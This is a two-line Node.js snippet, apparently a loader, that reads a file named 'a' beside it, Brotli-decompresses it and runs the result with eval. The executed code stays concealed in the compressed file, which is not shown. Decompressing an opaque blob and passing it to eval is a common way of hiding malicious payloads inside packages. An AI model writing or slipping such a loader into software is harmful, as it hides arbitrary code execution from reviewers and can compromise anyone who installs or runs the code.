const f=require('fs'),z0=require('zlib');
eval(z0.brotliDecompressSync(f.readFileSync(__dirname+'/a')).toString())
